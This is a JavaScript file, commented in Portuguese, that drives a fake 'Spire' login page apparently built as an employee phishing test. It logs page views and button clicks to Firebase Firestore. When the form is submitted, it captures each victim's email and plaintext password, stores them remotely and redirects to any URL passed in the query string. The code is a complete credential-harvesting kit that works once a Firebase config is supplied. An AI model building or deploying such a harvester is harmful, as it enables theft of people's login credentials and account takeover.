// ============================================================================
// PHISHING TRACKER — Spire login (teste de phishing)
// ----------------------------------------------------------------------------
// Registra no Firebase (Firestore) cada interação da página:
//   • page_view     — quando a página é aberta
//   • email_submit  — quando o colaborador clica em "Entrar" (grava e-mail E senha)
//   • google_click  — quando o colaborador clica em "Fazer Login com o Google"
//
// A configuração do Firebase fica em firebase-config.js (edite os placeholders).
// ============================================================================

(function () {
  "use strict";

  var config = window.FIREBASE_PHISHING_CONFIG || {};
  var isConfigured = config.apiKey && config.apiKey.indexOf("SUA_") !== 0;

  // ---------------------------------------------------------------------------
  // Parâmetros da URL do link enviado aos colaboradores
  //   ?u=nome.do.funcionario   → identifica quem é
  //   ?ref=campanha            → origem do clique (opcional)
  //   ?to=https://...          → para onde redirecionar após o "Entrar" (opcional)
  // ---------------------------------------------------------------------------
  var params = new URLSearchParams(window.location.search);
  var linkUser = params.get("u") || "";
  var linkRef = params.get("ref") || "";
  var redirectTo = params.get("to") || "";

  // ---------------------------------------------------------------------------
  // Inicialização do Firebase (SDK compat via CDN)
  // ---------------------------------------------------------------------------
  var db = null;

  function initFirebase() {
    if (!isConfigured) return false;
    try {
      firebase.initializeApp(config);
      db = firebase.firestore();
      return true;
    } catch (e) {
      console.error("[phishing] Falha ao inicializar o Firebase:", e);
      return false;
    }
  }

  // ---------------------------------------------------------------------------
  // Gravação de eventos
  // ---------------------------------------------------------------------------
  function recordEvent(type, extra) {
    var payload = {
      type: type,
      page: window.location.href,
      user: linkUser,
      ref: linkRef,
      userAgent: navigator.userAgent,
      createdAt: firebase.firestore.FieldValue.serverTimestamp()
    };
    if (extra) {
      for (var k in extra) {
        if (Object.prototype.hasOwnProperty.call(extra, k)) payload[k] = extra[k];
      }
    }

    if (db) {
      db.collection("phishing_events").add(payload).catch(function (e) {
        console.error("[phishing] Erro ao gravar evento:", e);
      });
    } else {
      // Sem Firebase configurado: loga no console para desenvolvimento.
      console.log("[phishing] Evento (sem Firebase):", payload);
    }
  }

  // ---------------------------------------------------------------------------
  // Carregamento assíncrono dos scripts do Firebase
  // ---------------------------------------------------------------------------
  function loadScript(src) {
    return new Promise(function (resolve, reject) {
      var s = document.createElement("script");
      s.src = src;
      s.onload = resolve;
      s.onerror = reject;
      document.head.appendChild(s);
    });
  }

  function boot() {
    loadScript("https://www.gstatic.com/firebasejs/10.12.2/firebase-app-compat.js")
      .then(function () {
        return loadScript("https://www.gstatic.com/firebasejs/10.12.2/firebase-firestore-compat.js");
      })
      .then(function () {
        if (initFirebase()) {
          recordEvent("page_view");
        } else {
          recordEvent("page_view"); // só console.log
        }
      })
      .catch(function (e) {
        console.error("[phishing] Falha ao carregar o SDK do Firebase:", e);
        recordEvent("page_view");
      });
  }

  // ---------------------------------------------------------------------------
  // Ações dos botões
  // ---------------------------------------------------------------------------
  function onSubmit(e) {
    e.preventDefault();
    var email = (document.getElementById("login-email") || {}).value || "";
    var password = (document.getElementById("login-password") || {}).value || "";
    recordEvent("email_submit", { email: email, password: password });
    if (redirectTo) {
      window.location.href = redirectTo;
    }
  }

  function onGoogleClick() {
    recordEvent("google_click");
    if (redirectTo) {
      window.location.href = redirectTo;
    }
  }

  document.addEventListener("DOMContentLoaded", function () {
    var form = document.querySelector("form");
    if (form) form.addEventListener("submit", onSubmit);

    var googleBtn = Array.prototype.find.call(document.querySelectorAll("button"), function (b) {
      return /google/i.test(b.textContent);
    });
    if (googleBtn) googleBtn.addEventListener("click", onGoogleClick);

    boot();
  });
})();